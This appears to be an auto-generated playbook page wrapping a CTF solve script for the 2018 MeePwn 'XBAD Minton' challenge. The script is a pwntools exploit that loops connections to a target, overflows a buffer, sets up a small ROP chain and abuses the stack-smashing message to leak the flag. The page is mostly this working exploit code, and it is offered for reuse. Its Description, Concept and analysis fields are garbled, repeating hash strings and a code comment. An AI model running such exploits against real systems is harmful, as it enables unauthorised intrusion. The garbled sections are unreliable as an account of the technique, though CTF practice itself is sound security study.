# XBAD Minton

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1620F92181847473`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/meepwn-ctf-2018-quals/XBAD Minton/solve.py
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/meepwn-ctf-2018-quals/XBAD%20Minton/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** 2018
**Difficulty:** 

## Description

9 56f144efb8a2d946c0381133773c1bfbe68c30f090086d98f24159487743d622 10 78842fceafe347b74ed2e8092c99069b1ec9af66c0ae673a9ee22fc6505d603e 11 c719d56fa430392ab85133a1d85f59bee83340616a7fc87d8bf3a3df5aae5612 5 54a8d4a1a1ac3628539f058ab40fe595fe07da5c2755db1da6b60120a5a975fb 7 127130e6edad263b39f9b563af1cfc208799cfd2d12622987cd8cafdbcba14a0 6 b6e425513dfd8cc6f36034173462acb655cbce5591e3363963b7b50a214ce62b #8 shits + stack cookie

## Concept

9 56f144efb8a2d946c0381133773c1bfbe68c30f090086d98f24159487743d622 10 78842fceafe347b74ed2e8092c99069b1ec9af66c0ae673a9ee22fc6505d603e 11 c719d56fa430392ab85133a1d85f59bee83340616a7fc87d8bf3a3df5aae5612 5 54a8d4a1a1ac3628539f058ab40fe595fe07da5c2755db1da6b60120a5a975fb 7 127130e6edad263b39f9b563af1cfc208799cfd2d12622987cd8cafdbcba14a0 6 b6e425513dfd8cc6f36034173462acb655cbce5591e3363963b7b50a214ce62b #8 shits + stack cookie

## Objective

Use the documented XBAD Minton script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- XBAD Minton
- miscellaneous

## Tools

pwntools

## Phases

### analysis: Review the documented script

9 56f144efb8a2d946c0381133773c1bfbe68c30f090086d98f24159487743d622 10 78842fceafe347b74ed2e8092c99069b1ec9af66c0ae673a9ee22fc6505d603e 11 c719d56fa430392ab85133a1d85f59bee83340616a7fc87d8bf3a3df5aae5612 5 54a8d4a1a1ac3628539f058ab40fe595fe07da5c2755db1da6b60120a5a975fb 7 127130e6edad263b39f9b563af1cfc208799cfd2d12622987cd8cafdbcba14a0 6 b6e425513dfd8cc6f36034173462acb655cbce5591e3363963b7b50a214ce62b #8 shits + stack cookie

**Expected:** The script's inputs and assumptions match the target.

### exploitation: XBAD Minton

Run the documented XBAD Minton script with challenge-specific values.

```python
from pwn import *
import time

token = <REDACTED_SECRET>" #6
#9 56f144efb8a2d946c0381133773c1bfbe68c30f090086d98f24159487743d622
#10 78842fceafe347b74ed2e8092c99069b1ec9af66c0ae673a9ee22fc6505d603e
#11 c719d56fa430392ab85133a1d85f59bee83340616a7fc87d8bf3a3df5aae5612
#5 54a8d4a1a1ac3628539f058ab40fe595fe07da5c2755db1da6b60120a5a975fb
#7 127130e6edad263b39f9b563af1cfc208799cfd2d12622987cd8cafdbcba14a0
#6 b6e425513dfd8cc6f36034173462acb655cbce5591e3363963b7b50a214ce62b

flagloc = 0x0000000000604070
putsplt = 0x401308
poprdi = 0x0000000000402f53
ropchain = [poprdi, flagloc, putsplt]
ropsice = ""
for i in ropchain:
	ropsice += p64(i)

for i in [1008]*200:
	print i
	r = remote("{target_ip}", 9997)
	try:
		r.recvuntil("Token> ")
		r.sendline(token)
		for b in range(9):
			print r.recvuntil("name?>", timeout=2)
			if b == 2:
				#8 shits + stack cookie
				r.sendline("A"*8)
				#r.interactive()
			elif b > 2:
				r.send(p64(flagloc)*(0x400/8-1))
			else:
				r.sendline("")
			#time.sleep(0.2)
		r.sendline("3")
		r.recvuntil("stack smashing detected", timeout=2)
		print r.recvline(timeout=2)
		r.interactive()
	except:
		r.close()
		i += 8
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/meepwn-ctf-2018-quals/XBAD Minton/solve.py`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/meepwn-ctf-2018-quals/XBAD%20Minton/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
